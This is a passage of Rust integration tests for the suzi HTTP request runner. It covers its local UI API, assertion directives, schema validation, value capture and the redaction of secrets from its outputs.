    let (_, stderr_text) = ui.stop();
    assert!(stderr_text.is_empty(), "unexpected stderr: {stderr_text}");
}

#[test]
fn local_browser_ui_targets_exact_request_identity_across_duplicate_names() {
    let dir = TestDir::new("uitarget");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "a.http",
        &format!("# @name ping\nGET {base}/first\n###\n# @name ping\nGET {base}/second\n"),
    );
    dir.write(
        "nested/b.http",
        &format!("# @name ping\nGET {base}/other\n"),
    );
    let mut ui = UiChild::start(dir.path(), &["ui", "--port", "0"], &[]);
    let hits_before = server.request_count();

    let (status, _, body) = http_get(&ui, "/api/requests");
    assert_eq!(status, 200, "{body}");
    let listed: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        listed,
        serde_json::json!([
            {
                "file": "a.http",
                "index": 1,
                "name": "ping",
                "method": "GET",
                "url": format!("{base}/first"),
                "tags": [],
            },
            {
                "file": "a.http",
                "index": 2,
                "name": "ping",
                "method": "GET",
                "url": format!("{base}/second"),
                "tags": [],
            },
            {
                "file": "nested/b.http",
                "index": 1,
                "name": "ping",
                "method": "GET",
                "url": format!("{base}/other"),
                "tags": [],
            }
        ])
    );

    let run = |body: &str| http_post(&ui, "/api/run", body);
    let (status, _, body) =
        run(r#"{"dry_run":true,"targets":[{"file":"nested/b.http","index":1}]}"#);
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(doc["results"][0]["file"], "nested/b.http");
    assert_eq!(doc["results"][0]["name"], "ping");
    assert_eq!(doc["results"][0]["url"], format!("{base}/other"));

    let (status, _, body) = run(r#"{"dry_run":true,"targets":[{"file":"a.http","index":2}]}"#);
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(doc["summary"]["total"], 1);
    assert_eq!(doc["results"][0]["url"], format!("{base}/second"));

    let (status, _, body) = run(
        r#"{"dry_run":true,"targets":[{"file":"a.http","index":1},{"file":"nested/b.http","index":1}]}"#,
    );
    assert_eq!(status, 200, "{body}");
    let doc: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(doc["summary"]["total"], 2);
    assert_eq!(doc["results"][0]["url"], format!("{base}/first"));
    assert_eq!(doc["results"][1]["url"], format!("{base}/other"));

    for bad in [
        r#"{"dry_run":true,"targets":"a.http"}"#,
        r#"{"dry_run":true,"targets":[{"file":"a.http","index":0}]}"#,
        r#"{"dry_run":true,"targets":[{"file":"a.http","index":"1"}]}"#,
        r#"{"dry_run":true,"targets":[{"file":"a.http"}]}"#,
        r#"{"dry_run":true,"targets":[{"file":"a.http","index":99}]}"#,
        r#"{"dry_run":true,"targets":[{"file":"missing.http","index":1}]}"#,
    ] {
        let (status, _, body) = run(bad);
        assert_eq!(status, 400, "{bad} -> {body}");
        let error: Value = serde_json::from_str(&body).unwrap();
        assert!(error["error"].is_string(), "{body}");
    }
    assert_eq!(
        server.request_count(),
        hits_before,
        "dry-runs and rejected targets must not send HTTP"
    );

    let (_, stderr_text) = ui.stop();
    assert!(stderr_text.is_empty(), "unexpected stderr: {stderr_text}");
}

#[test]
fn local_browser_ui_caps_concurrent_connections() {
    let dir = TestDir::new("uicap");
    dir.write("a.http", "GET https://example.invalid/ping\n");
    let mut ui = UiChild::start(dir.path(), &["ui", "--port", "0"], &[]);
    let mut held = Vec::new();
    for _ in 0..suzi_http::ui::MAX_CONCURRENT_CONNECTIONS {
        let mut stream = TcpStream::connect(&ui.addr).unwrap();
        stream
            .set_write_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        let partial = format!("GET / HTTP/1.1\r\nHost: {}\r\n", ui.addr);
        stream.write_all(partial.as_bytes()).unwrap();
        held.push(stream);
    }
    let request = format!(
        "GET /api/requests HTTP/1.1\r\nHost: {}\r\nOrigin: http://{}\r\nX-Suzi-Token: {}\r\nConnection: close\r\n\r\n",
        ui.addr, ui.addr, ui.token
    );
    let (status, headers, body) = http_call(&ui.addr, &request);
    assert_eq!(status, 503, "{body}");
    let error: Value = serde_json::from_str(&body).unwrap();
    assert!(
        error["error"]
            .as_str()
            .unwrap()
            .contains("too many concurrent connections"),
        "{body}"
    );
    assert_framing(&headers);
    assert_no_cors(&headers);
    drop(held);

    let (_, stderr_text) = ui.stop();
    assert!(stderr_text.is_empty(), "unexpected stderr: {stderr_text}");
}

fn read_request<R: Read>(stream: &mut R) -> Option<Recorded> {
    let mut buf: Vec<u8> = Vec::new();
    let mut chunk = [0u8; 4096];
    let mut header_end: Option<usize> = None;
    loop {
        let n = stream.read(&mut chunk).ok()?;
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&chunk[..n]);
        if header_end.is_none()
            && let Some(pos) = find_bytes(&buf, b"\r\n\r\n")
        {
            header_end = Some(pos + 4);
        }
        if let Some(he) = header_end {
            let head = String::from_utf8_lossy(&buf[..he - 4]).to_string();
            let content_length = head
                .lines()
                .filter_map(|line| line.split_once(':'))
                .find(|(name, _)| name.eq_ignore_ascii_case("content-length"))
                .and_then(|(_, value)| value.trim().parse::<usize>().ok())
                .unwrap_or(0);
            if buf.len() >= he + content_length {
                break;
            }
        }
    }
    let he = header_end?;
    let head = String::from_utf8_lossy(&buf[..he - 4]).to_string();
    let mut lines = head.lines();
    let request_line = lines.next()?;
    let mut parts = request_line.split_whitespace();
    let method = parts.next()?.to_string();
    let target = parts.next()?.to_string();
    let mut headers = BTreeMap::new();
    for line in lines {
        if let Some((name, value)) = line.split_once(':') {
            headers.insert(name.trim().to_ascii_lowercase(), value.trim().to_string());
        }
    }
    let content_length = headers
        .get("content-length")
        .and_then(|v| v.parse::<usize>().ok())
        .unwrap_or(0);
    let body_start = he;
    let body_end = (body_start + content_length).min(buf.len());
    let body_bytes = buf[body_start..body_end].to_vec();
    let body = String::from_utf8_lossy(&body_bytes).to_string();
    Some(Recorded {
        method,
        target,
        headers,
        body,
        body_bytes,
    })
}

fn find_bytes(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).position(|w| w == needle)
}

fn write_response<W: Write>(stream: &mut W, response: Response) {
    let mut head = format!(
        "HTTP/1.1 {} OK\r\nContent-Length: {}\r\nConnection: close\r\n",
        response.status,
        response.body.len()
    );
    for (name, value) in &response.headers {
        head.push_str(&format!("{name}: {value}\r\n"));
    }
    head.push_str("\r\n");
    let _ = stream.write_all(head.as_bytes());
    let _ = stream.write_all(&response.body);
    let _ = stream.flush();
}

fn suzi(dir: &Path, args: &[&str]) -> Output {
    suzi_with_env(dir, args, &[])
}

fn suzi_command(dir: &Path, args: &[&str], envs: &[(&str, &str)]) -> Command {
    let mut cmd = suzi_bin();
    let home = std::env::temp_dir().join(format!("suzi-it-empty-home-{}", std::process::id()));
    let _ = fs::create_dir_all(&home);
    cmd.current_dir(dir)
        .args(args)
        .env("HOME", &home)
        .env("XDG_CONFIG_HOME", &home)
        .env_remove("SUZI_SECRET_API_TOKEN")
        .env_remove("SUZI_SECRET_DRY_TOK")
        .env_remove("BASE_URL")
        .env_remove("SUZI_IT_ENV_PLAIN")
        .env_remove("SUZI_IT_ENV_PREC");
    for key in [
        "HTTP_PROXY",
        "http_proxy",
        "HTTPS_PROXY",
        "https_proxy",
        "NO_PROXY",
        "no_proxy",
        "ALL_PROXY",
        "all_proxy",
    ] {
        cmd.env_remove(key);
    }
    for (key, value) in envs {
        cmd.env(key, value);
    }
    cmd
}

fn suzi_with_env(dir: &Path, args: &[&str], envs: &[(&str, &str)]) -> Output {
    suzi_command(dir, args, envs).output().unwrap()
}

fn spawn_suzi_with_env(dir: &Path, args: &[&str], envs: &[(&str, &str)]) -> Child {
    suzi_command(dir, args, envs)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap()
}

fn suzi_piped(dir: &Path, args: &[&str], input: &str) -> Output {
    let home = std::env::temp_dir().join(format!("suzi-it-empty-home-{}", std::process::id()));
    let _ = fs::create_dir_all(&home);
    let mut child = suzi_bin()
        .current_dir(dir)
        .args(args)
        .env("HOME", &home)
        .env("XDG_CONFIG_HOME", &home)
        .env_remove("SUZI_SECRET_API_TOKEN")
        .env_remove("SUZI_SECRET_DRY_TOK")
        .env_remove("BASE_URL")
        .env_remove("HTTP_PROXY")
        .env_remove("HTTPS_PROXY")
        .env_remove("NO_PROXY")
        .env_remove("ALL_PROXY")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    // suzi may reject its settings and exit before it reads the input.
    if let Err(err) = child.stdin.take().unwrap().write_all(input.as_bytes()) {
        assert_eq!(err.kind(), std::io::ErrorKind::BrokenPipe, "{err}");
    }
    child.wait_with_output().unwrap()
}

fn stdout(out: &Output) -> String {
    String::from_utf8_lossy(&out.stdout).to_string()
}

fn stderr(out: &Output) -> String {
    String::from_utf8_lossy(&out.stderr).to_string()
}

fn form_pairs(body: &str) -> BTreeMap<String, String> {
    body.split('&')
        .filter_map(|pair| pair.split_once('='))
        .map(|(key, value)| (key.to_string(), percent_decode(value)))
        .collect()
}

fn percent_decode(value: &str) -> String {
    let bytes = value.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            let hex = std::str::from_utf8(&bytes[i + 1..i + 3]).unwrap();
            if let Ok(byte) = u8::from_str_radix(hex, 16) {
                out.push(byte);
                i += 3;
                continue;
            }
        }
        out.push(if bytes[i] == b'+' { b' ' } else { bytes[i] });
        i += 1;
    }
    String::from_utf8(out).unwrap()
}

fn json(out: &Output) -> Value {
    serde_json::from_str(&stdout(out)).unwrap_or_else(|e| {
        panic!(
            "stdout was not JSON ({e}): {:?}, stderr: {:?}",
            stdout(out),
            stderr(out)
        )
    })
}

fn error_envelopes(out: &Output) -> Vec<Value> {
    stderr(out)
        .lines()
        .filter(|line| !line.trim().is_empty())
        .map(|line| {
            serde_json::from_str(line)
                .unwrap_or_else(|e| panic!("stderr line is not a JSON envelope ({e}): {line:?}"))
        })
        .collect()
}

#[test]
fn status_assert_pass_fail_exit_codes() {
    let dir = TestDir::new("status");
    let server = TestServer::start();
    dir.write(
        "ok.http",
        &format!(
            "# @name ping\n# @assert status == 200\n# @assert status != 404\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "ok.http"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(text.starts_with("PASS  ping  200  "), "{}", text);
    assert!(
        text.contains("Summary: 1 passed, 0 failed, 1 total\n"),
        "{}",
        text
    );

    dir.write(
        "fail.http",
        &format!(
            "# @name bad\n# @assert status == 201\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "fail.http"]);
    assert_eq!(out.status.code(), Some(1));
    let text = stdout(&out);
    assert!(text.contains("FAIL  bad  200  "), "{}", text);
    assert!(text.contains("  status == 201 (actual: 200)\n"), "{}", text);
    assert!(
        text.contains("Summary: 0 passed, 1 failed, 1 total\n"),
        "{}",
        text
    );
}

#[test]
fn jsonpath_eq_ne_contains_pass_and_fail() {
    let dir = TestDir::new("jsonpath");
    let server = TestServer::start();
    dir.write(
        "pass.http",
        &format!(
            "\
# @assert jsonpath $.data[0].id == u1
# @assert jsonpath $.data[0].id != u2
# @assert jsonpath $.data[0].id contains u
GET {}/assert-json
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "pass.http", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert!(
        value["results"][0]["assertions"]
            .as_array()
            .unwrap()
            .iter()
            .all(|a| a["passed"] == true)
    );

    dir.write(
        "fail.http",
        &format!(
            "\
# @assert jsonpath $.data[0].id == u1
# @assert jsonpath $.data[0].id != u1
# @assert jsonpath $.data[0].id contains z
GET {}/assert-json
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "fail.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert!(assertions[0]["passed"] == true);
    assert!(assertions[1]["passed"] == false);
    assert_eq!(assertions[1]["actual"], "u1");
    assert!(assertions[2]["passed"] == false);
    assert_eq!(assertions[2]["actual"], "u1");
    assert!(value["results"][0]["error"].is_null());
}

#[test]
fn jsonpath_missing_and_not_json_fail_without_error() {
    let dir = TestDir::new("notjson");
    let server = TestServer::start();
    dir.write(
        "notjson.http",
        &format!(
            "# @assert status == 200\n# @assert jsonpath $.x != y\nGET {}/notjson\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "notjson.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert!(assertions[0]["passed"] == true);
    assert!(assertions[1]["passed"] == false);
    assert_eq!(assertions[1]["actual"], "not JSON");
    assert!(value["results"][0]["error"].is_null());
    assert_eq!(value["results"][0]["status"], 200);

    dir.write(
        "missing.http",
        &format!(
            "# @assert jsonpath $.nope == x\nGET {}/assert-json\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "missing.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    assert_eq!(value["results"][0]["assertions"][0]["passed"], false);
    assert_eq!(value["results"][0]["assertions"][0]["actual"], "<missing>");
    assert!(value["results"][0]["error"].is_null());
}

#[test]
fn body_and_regex_assertions_pass_and_fail() {
    let dir = TestDir::new("newasserts");
    let server = TestServer::start();
    dir.write(
        "pass.http",
        &format!(
            "\
# @name regex-pass
# @assert body contains \"hdr-token-4c1e\"
# @assert body contains dup
# @assert body matches \"dup\":\"one, two\"
# @assert jsonpath $.dup matches ^one, two$
# @assert header X-Dup matches ^one, two$
# @assert header x-token matches ^hdr-token-[0-9a-f]+$
# @assert duration >= 0
# @assert duration <= 60000
GET {}/header-echo
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "pass.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(value["results"][0]["status"], 200);
    assert!(value["results"][0]["error"].is_null());
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 8);
    assert!(assertions.iter().all(|a| a["passed"] == true), "{value}");
    for assertion in &assertions[..6] {
        assert_eq!(assertion["actual"], "match", "{value}");
    }
    let duration = value["results"][0]["duration_ms"].as_u64().unwrap();
    assert_eq!(assertions[6]["actual"], format!("{duration}ms"));
    assert_eq!(assertions[7]["actual"], format!("{duration}ms"));

    dir.write(
        "fail.http",
        &format!(
            "\
# @name regex-fail
# @assert body contains absent-body-marker
# @assert body matches ^absent-regex$
# @assert jsonpath $.dup matches ^nope$
# @assert header X-Dup matches ^nope$
# @assert jsonpath $.missing matches .
# @assert header X-Missing matches .
# @assert duration < 0
GET {}/header-echo
",
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "fail.http", "--json", "--junit", "report.xml"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    assert_eq!(value["results"][0]["status"], 200);
    assert!(value["results"][0]["error"].is_null());
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 7);
    assert!(assertions.iter().all(|a| a["passed"] == false), "{value}");
    for assertion in &assertions[..4] {
        assert_eq!(assertion["actual"], "no match", "{value}");
    }
    assert_eq!(assertions[4]["actual"], "<missing>");
    assert_eq!(assertions[5]["actual"], "<missing>");
    let duration = value["results"][0]["duration_ms"].as_u64().unwrap();
    let duration_actual = format!("{duration}ms");
    assert_eq!(assertions[6]["actual"], duration_actual);

    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(xml.contains("<failure message="), "{xml}");
    assert!(
        xml.contains("assertion failed: body contains absent-body-marker (actual: no match)"),
        "{xml}"
    );
    assert!(
        xml.contains("assertion failed: body matches ^absent-regex$ (actual: no match)"),
        "{xml}"
    );
    assert!(
        xml.contains("assertion failed: header X-Dup matches ^nope$ (actual: no match)"),
        "{xml}"
    );
    assert!(
        xml.contains(&format!(
            "assertion failed: duration &lt; 0 (actual: {duration_actual})"
        )),
        "{xml}"
    );

    let human = suzi(dir.path(), &["run", "fail.http"]);
    assert_eq!(human.status.code(), Some(1), "stderr: {}", stderr(&human));
    let human_text = stdout(&human);
    assert_eq!(
        human_text.matches("(actual: no match)").count(),
        4,
        "{human_text}"
    );
    assert_eq!(
        human_text.matches("(actual: <missing>)").count(),
        2,
        "{human_text}"
    );
    assert!(
        human_text.lines().any(
            |line| line.trim_start().starts_with("duration < 0 (actual: ") && line.ends_with("ms)")
        ),
        "{human_text}"
    );
    assert!(
        human_text.contains("Summary: 0 passed, 1 failed, 1 total\n"),
        "{human_text}"
    );

    dir.write(
        "notjson.http",
        &format!(
            "\
# @assert jsonpath $.x matches .
# @assert body contains \"not json\"
# @assert body matches ^not\\s+json$
GET {}/notjson
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "notjson.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert!(value["results"][0]["error"].is_null());
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert_eq!(assertions[0]["passed"], false);
    assert_eq!(assertions[0]["actual"], "not JSON");
    assert_eq!(assertions[1]["passed"], true);
    assert_eq!(assertions[1]["actual"], "match");
    assert_eq!(assertions[2]["passed"], true);
    assert_eq!(assertions[2]["actual"], "match");
}

#[test]
fn invalid_regex_and_duration_directives_are_parse_errors_with_line() {
    let dir = TestDir::new("newassertparse");
    let server = TestServer::start();
    let cases = [
        ("# @assert body matches (", "invalid regex"),
        ("# @assert jsonpath $.x matches [", "invalid regex"),
        ("# @assert header X-Token matches *", "invalid regex"),
        ("# @assert duration < -1", "malformed @assert"),
        ("# @assert duration ~ 5", "malformed @assert"),
        ("# @assert duration <= 1.5", "malformed @assert"),
        ("# @assert body matches", "malformed @assert"),
        (
            "# @capture tok = body regex (",
            "invalid regex in @capture directive",
        ),
        (
            "# @capture tok = body regex",
            "malformed @capture directive",
        ),
        (
            "# @capture tok = status extra",
            "malformed @capture directive",
        ),
        ("# @assert schema", "malformed @assert"),
        ("# @assert schema {", "invalid inline JSON schema"),
        (
            "# @assert schema [1]",
            "schema root must be a JSON object or boolean",
        ),
        ("# @assert schema {\"type\":\"bogus\"}", "unknown type"),
        (
            "# @assert schema missing-schema.json",
            "failed to read schema file",
        ),
        (
            "# @assert schema bad-schema.json",
            "invalid JSON schema file",
        ),
        ("# @assert jsonpath $.x type", "malformed @assert"),
        ("# @assert jsonpath $.x type bogus", "malformed @assert"),
        (
            "# @assert jsonpath $.x type string extra",
            "malformed @assert",
        ),
        ("# @assert jsonpath $.x exists extra", "malformed @assert"),
    ];
    dir.write("bad-schema.json", "{");
    for (i, (directive, expected)) in cases.iter().enumerate() {
        let file = format!("bad{i}.http");
        dir.write(
            &file,
            &format!("# comment\n{directive}\nGET {}/status/200\n", server.base()),
        );
        let out = suzi(dir.path(), &["run", &file]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{directive}: stderr: {}",
            stderr(&out)
        );
        assert_eq!(stdout(&out), "", "{directive}");
        let err = stderr(&out);
        assert!(err.contains(&format!("{file}:2:")), "{directive}: {err}");
        assert!(err.contains(expected), "{directive}: {err}");
        assert_eq!(server.request_count(), 0, "no sends for {directive}");
    }

    let outside_name = format!(
        "{}-outside-schema.json",
        dir.path().file_name().unwrap().to_str().unwrap()
    );
    let outside = dir.path().parent().unwrap().join(&outside_name);
    fs::write(&outside, "{}").unwrap();
    dir.write(
        "escape-schema.http",
        &format!(
            "# @assert schema ../{outside_name}\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "escape-schema.http"]);
    let _ = fs::remove_file(&outside);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("escapes the request directory"),
        "stderr: {}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);

    dir.write("oversized-schema.json", &" ".repeat(1024 * 1024 + 1));
    dir.write(
        "oversized-schema.http",
        &format!(
            "# @assert schema oversized-schema.json\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "oversized-schema.http"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("exceeds 1048576 bytes"),
        "stderr: {}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);

    dir.write(
        "directory-schema.http",
        &format!("# @assert schema .\nGET {}/status/200\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "directory-schema.http"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("is not a regular file"),
        "stderr: {}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn exists_type_and_schema_assertions_pass_and_fail() {
    let dir = TestDir::new("newassertpass");
    let server = TestServer::start();
    dir.write(
        "schemas/shapes.json",
        r#"{"type":"object","required":["str","arr"],"properties":{"str":{"type":"string"},"num":{"type":"number"},"flag":{"type":"boolean"},"arr":{"type":"array","items":{"type":"integer"}},"obj":{"type":"object","properties":{"id":{"const":"u1"}},"required":["id"]},"nil":{"type":["string","null"]}}}"#,
    );
    dir.write(
        "pass.http",
        &format!(
            "\
# @name shapes-pass
# @assert jsonpath $.nil exists
# @assert jsonpath $.str type string
# @assert jsonpath $.num type number
# @assert jsonpath $.flag type boolean
# @assert jsonpath $.arr type array
# @assert jsonpath $.obj type object
# @assert jsonpath $.nil type null
# @assert schema schemas/shapes.json
GET {}/assert-shapes
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "pass.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let value = json(&out);
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 8);
    for assertion in assertions {
        assert_eq!(assertion["passed"], true, "{assertion}");
    }
    assert_eq!(assertions[0]["actual"], "present");
    assert_eq!(assertions[1]["actual"], "string");
    assert_eq!(assertions[6]["actual"], "null");
    assert_eq!(assertions[7]["actual"], "valid");

    dir.write(
        "fail.http",
        &format!(
            "\
# @name shapes-fail
# @assert jsonpath $.missing exists
# @assert jsonpath $.missing type string
# @assert jsonpath $.str type number
# @assert jsonpath $.nil type string
# @assert schema {{\"type\":\"object\",\"required\":[\"missing\"],\"properties\":{{\"str\":{{\"type\":\"number\"}}}}}}
GET {}/assert-shapes
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "fail.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let value = json(&out);
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 5);
    assert_eq!(assertions[0]["passed"], false);
    assert_eq!(assertions[0]["actual"], "<missing>");
    assert_eq!(assertions[1]["actual"], "<missing>");
    assert_eq!(assertions[2]["actual"], "string");
    assert_eq!(assertions[3]["actual"], "null");
    assert_eq!(assertions[4]["passed"], false);
    let schema_actual = assertions[4]["actual"].as_str().unwrap();
    assert!(
        schema_actual.contains("$.str: expected number, got string"),
        "{schema_actual}"
    );
    assert!(
        schema_actual.contains("$.missing: required property is missing"),
        "{schema_actual}"
    );

    dir.write(
        "notjson.http",
        &format!(
            "\
# @name shapes-notjson
# @assert jsonpath $.x exists
# @assert jsonpath $.x type string
# @assert schema {{\"type\":\"object\"}}
GET {}/notjson
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "notjson.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let value = json(&out);
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    for assertion in assertions {
        assert_eq!(assertion["passed"], false, "{assertion}");
        assert_eq!(assertion["actual"], "not JSON", "{assertion}");
    }
}

#[test]
fn schema_assertion_error_paths_are_redacted() {
    let dir = TestDir::new("newassertredactpath");
    let server = TestServer::start();
    let secret = "schema-path-secret-9a3b";
    dir.write(
        "schema-redact.http",
        &format!(
            "\
# @name schema-redact
# @assert schema {{\"type\":\"object\",\"additionalProperties\":{{\"type\":\"string\"}}}}
GET {}/schema-secret?token={{{{secret:it_schema_path}}}}
",
            server.base()
        ),
    );
    let env = [("SUZI_SECRET_IT_SCHEMA_PATH", secret)];
    let out = suzi_with_env(
        dir.path(),
        &[
            "run",
            "schema-redact.http",
            "--json",
            "--junit",
            "report.xml",
        ],
        &env,
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let stdout_text = stdout(&out);
    let stderr_text = stderr(&out);
    assert!(
        !stdout_text.contains(secret),
        "secret leaked: {stdout_text}"
    );
    assert!(!stderr_text.contains(secret));
    let value = json(&out);
    let assertion = &value["results"][0]["assertions"][0];
    assert_eq!(assertion["passed"], false);
    assert_eq!(
        assertion["actual"],
        "$[\"***\"]: expected string, got number"
    );
    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(!xml.contains(secret), "junit leaked secret: {xml}");
    assert!(
        xml.contains("***") && xml.contains("expected string, got number"),
        "{xml}"
    );

    let human = suzi_with_env(dir.path(), &["run", "schema-redact.http"], &env);
    assert_eq!(human.status.code(), Some(1), "stderr: {}", stderr(&human));
    assert!(!stdout(&human).contains(secret), "human leaked secret");
    assert!(!stderr(&human).contains(secret));
    assert!(stdout(&human).contains("***"), "{}", stdout(&human));
}

#[test]
fn new_assertion_failures_redact_and_junit_escape() {
    let dir = TestDir::new("newassertredact");
    let server = TestServer::start();
    let secret = "assert-secret-4b2c";
    dir.write(
        "redact.http",
        &format!(
            "\
# @name redact
# @assert body contains absent-body-marker
# @assert body matches ^absent<&>$
# @assert header X-Echo-Target matches ^absent<&>$
# @assert header X-Echo-Custom matches ^absent<&>$
GET {}/redact-echo?token={{{{secret:it_assert}}}}
X-Custom: <custom&secret>
",
            server.base()
        ),
    );
    let env = [("SUZI_SECRET_IT_ASSERT", secret)];
    let out = suzi_with_env(
        dir.path(),
        &["run", "redact.http", "--json", "--junit", "report.xml"],
        &env,
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let stdout_text = stdout(&out);
    let stderr_text = stderr(&out);
    assert!(
        !stdout_text.contains(secret),
        "secret leaked: {stdout_text}"
    );
    assert!(!stderr_text.contains(secret));
    let value = json(&out);
    assert_eq!(value["results"][0]["status"], 200);
    assert!(value["results"][0]["error"].is_null());
    let assertions = value["results"][0]["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 4);
    for assertion in assertions {
        assert_eq!(assertion["passed"], false, "{value}");
        assert_eq!(assertion["actual"], "no match", "{value}");
    }
    assert!(
        value["results"][0]["response"]["headers"]["x-echo-target"]
            .as_str()
            .unwrap()
            .contains("***")
    );

    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(!xml.contains(secret), "junit leaked secret: {xml}");
    assert!(
        xml.contains("assertion failed: body matches ^absent&lt;&amp;&gt;$ (actual: no match)"),
        "{xml}"
    );
    assert!(
        xml.contains(
            "assertion failed: header X-Echo-Target matches ^absent&lt;&amp;&gt;$ (actual: no match)"
        ),
        "{xml}"
    );
    assert!(
        xml.contains(
            "assertion failed: header X-Echo-Custom matches ^absent&lt;&amp;&gt;$ (actual: no match)"
        ),
        "{xml}"
    );

    let human = suzi_with_env(dir.path(), &["run", "redact.http"], &env);
    assert_eq!(human.status.code(), Some(1), "stderr: {}", stderr(&human));
    let human_stdout = stdout(&human);
    let human_stderr = stderr(&human);
    assert!(
        !human_stdout.contains(secret),
        "human leaked secret: {human_stdout}"
    );
    assert!(!human_stderr.contains(secret));
    assert_eq!(
        human_stdout.matches("(actual: no match)").count(),
        4,
        "{human_stdout}"
    );
    assert!(
        human_stdout.contains("Summary: 0 passed, 1 failed, 1 total\n"),
        "{human_stdout}"
    );
}

#[test]
fn capture_chain_and_redaction_everywhere() {
    let dir = TestDir::new("capture");
    let server = TestServer::start();
    dir.write(
        "chain.http",
        &format!(
            "\
# @name login
# @capture token = jsonpath $.access_token
POST {}/login
Content-Type: application/json

{{\"user\":\"me\"}}

###
# @name get-me
# @assert status == 200
# @assert jsonpath $.data.id == u1
GET {}/me?token={{{{token}}}}
Authorization: Bearer {{{{token}}}}
",
            server.base(),
            server.base()
        ),
    );

    let out = suzi(dir.path(), &["run", "chain.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let stdout_json = stdout(&out);
    let stderr_text = stderr(&out);
    assert!(
        !stdout_json.contains("tok-secret-9f3a"),
        "token leaked: {stdout_json}"
    );
    assert!(!stderr_text.contains("tok-secret-9f3a"));
    // Documented limit: unknown credentials in responses stay untouched.
    assert!(stdout_json.contains("unknown-cred-777"));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    assert!(
        value["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("\"access_token\":\"***\"")
    );
    assert!(
        value["results"][1]["url"]
            .as_str()
            .unwrap()
            .contains("token=***")
    );
    assert!(
